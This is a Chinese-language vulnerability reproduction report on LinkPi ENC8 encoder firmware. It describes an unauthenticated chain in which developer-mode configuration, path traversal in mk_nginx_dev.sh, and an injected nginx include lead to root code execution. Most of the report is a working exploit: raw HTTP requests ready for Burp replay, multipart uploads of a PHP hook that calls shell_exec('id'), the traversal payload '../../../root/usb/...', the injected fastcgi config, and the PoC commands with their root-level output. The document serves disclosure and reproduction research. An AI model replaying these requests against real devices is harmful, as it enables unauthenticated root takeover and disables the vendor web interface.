# VULN-relay-devmode-nginxconf-rce —— LinkPi ENC8 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:341-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /<hook>.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/<dir>/{w,n}` 落地 `project.json`、`hook.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /<hook>.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /<hook>.php` 返回 `DEVMODE_<nonce>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/<dir>/w;` 与 `include /link/script/project/../../../root/usb/<dir>/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `6bdb5c806d71ea0791875a53c051cfa2a63b49c8f61a9bd9217e03f099576a51`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 另外，vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放一个 qemu shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 里的 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 仍运行同一 vendor 二进制（与 ENC4 HI3531DV200 交付相同做法）。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -ef | grep 'nginx: master process'`）决定 reload 还是另起 nginx。ENC8 的 vendor nginx 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL，入口用 qemu-aarch64-static 运行它；qemu-user 下 /proc/<pid>/cmdline 是 qemu 自己的 argv，guest 里的 setproctitle 不可见，`ps -ef` 看不到 `nginx: master process`。真机上 nginx 原生运行、该串可见。因此本轮入口用含 `nginx: master process` 的 qemu 路径名（symlink）启动同一个 vendor 二进制，使 `procExists nginx` 的结果与真机一致；不改厂商文件、不改脚本。
- 与已交付条目的关系：`CVE-2026-155911` 与 `VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动。容器入口以 qemu-aarch64-static 运行 vendor nginx（UPX 3.94 二进制在本 VM 原生执行 SIGILL），并以带 `nginx: master process` 串的 qemu 路径名启动 master，使 vendor `mk_nginx_dev.sh` 的 `procExists nginx`（`ps -ef | grep 'nginx: master process'`）与真机一致；`/usr/nginx/sbin/nginx` 为 qemu shim，指向原 vendor 二进制 `nginx.vendor`。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_0eed8678.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 72 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 86 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 100 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 114 | `POST /link/relay.php` | 200 |  |
| 127 | `GET /hook_0eed8678.php` | 404 |  |
| 140 | `POST /link/relay.php` | 200 |  |
| 153 | `GET /hook_0eed8678.php` | 200 |  |
| 165 | `GET /login.php` | 404 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=26e70289d6981a93df7b2dac2844cb84; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_0eed8678.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_d335971c"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=31827e96a8ac1a00fbdb1c6d3ac62684; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_d335971c", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=ab301b929d510d5fbfb4118e0f8c00f6; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe60de29065c512dc0
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

------vulprobe60de29065c512dc0
Content-Disposition: form-data; name="path"

dm_d335971c
------vulprobe60de29065c512dc0
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe60de29065c512dc0--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=46ea2004af5b6d1aca0ac16118878507; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 6 步：准备：上传 `hook_<hex>.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobefdeb4826d40a5f7d
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

------vulprobefdeb4826d40a5f7d
Content-Disposition: form-data; name="path"

dm_d335971c/w
------vulprobefdeb4826d40a5f7d
Content-Disposition: form-data; name="file"; filename="hook_0eed8678.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-6d7ea237009fd89a672c70fa|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobefdeb4826d40a5f7d--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3027c239373de3a3abcc70b505d75823; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobeaa98b10b75fe8dac
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

------vulprobeaa98b10b75fe8dac
Content-Disposition: form-data; name="path"

dm_d335971c/n
------vulprobeaa98b10b75fe8dac
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_0eed8678.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_d335971c/w/hook_0eed8678.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobeaa98b10b75fe8dac--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=f02cd909552e73db7851eb3a8486f44f; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_d335971c", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=4c8af6d625479695919a5a9d026ffbc8; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_0eed8678.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_d335971c", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5c41c1a75348c25692c4c334492e5244; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_0eed8678.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-6d7ea237009fd89a672c70fa|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6d7ea237009fd89a672c70fa
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `6bdb5c806d71ea0791875a53c051cfa2a63b49c8f61a9bd9217e03f099576a51`
- nonce：`RV-6d7ea237009fd89a672c70fa`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57821`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_0eed8678.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_d335971c/{w,n} unauthenticated: HTTP 200 /dm_d335971c:success,dm_d335971c/w:success,dm_d335971c/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_d335971c/project.json:success,dm_d335971c/w/hook_0eed8678.php:success,dm_d335971c/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_0eed8678.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_0eed8678.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-6d7ea237009fd89a672c70fa/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付（relay 未认证派发器与 sink 词表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（341-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 本轮新挖掘（未见于之前各机型交付）
